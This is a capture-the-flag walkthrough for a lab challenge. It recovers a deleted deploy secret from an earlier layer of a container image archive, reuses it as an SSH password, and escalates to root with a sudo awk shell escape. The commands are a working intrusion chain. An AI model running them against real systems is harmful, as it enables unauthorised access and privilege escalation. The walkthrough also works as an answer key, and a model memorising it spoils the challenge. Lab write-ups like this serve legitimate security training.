# Cloudbreak Pipeline — Layers — live-platform walkthrough

Verified 2026-12-17 against a real orchestrator-provisioned instance
(docker backend): all 10 real flags obtained via genuine exploitation,
no shortcuts. No bugs found — nothing needed fixing.

```
curl http://<host>:<web_port>/docs         # Flag 1
curl http://<host>:<web_port>/changelog    # Flag 2 + hint: /artifacts/nimbus-build-artifact.tar

curl http://<host>:<web_port>/artifacts/nimbus-build-artifact.tar -o layers.tar
tar tf layers.tar
# layer-00/etc/nimbus/README.txt, layer-01/.../deploy-secrets.env,
# layer-02/.../build.conf, layer-03/.../.wh.deploy-secrets.env (a real
# zero-length OCI whiteout marker), layer-04/.../build-info.txt

tar xOf layers.tar layer-04/var/nimbus/build-info.txt     # Flag 3
tar xOf layers.tar layer-02/etc/nimbus/build.conf          # Flag 4 + points at the whited-out path
# layer-03's whiteout is 0 bytes -- confirms deletion, not content.
tar xOf layers.tar layer-01/etc/nimbus/deploy-secrets.env  # Flag 5 -- DEPLOY_API_KEY=<this value>
# This Flag 5 value IS the ci-bot SSH password (the real OCI
# "deleted but still in an earlier layer" archaeology lesson).

ssh ci-bot@<host> -p <ssh_port>    # password: Flag 5's own value
cat /etc/nimbus-ci-welcome.txt     # Flag 6 (post-login-only confirmation)
cat user.txt                       # Flag 7
cat notes.txt; sudo -l             # -> /usr/bin/awk
sudo awk 'BEGIN {system("/bin/sh")}'
cat /var/log/ci-pipeline-audit.log                # Flag 8 (root-only, via awk GTFOBins escape)
cat /root/decommission_notes.txt /root/root.txt   # Flags 9-10
id -u   # -> 0, confirms a genuine full root shell, not just file reads
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-veteran-layers:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
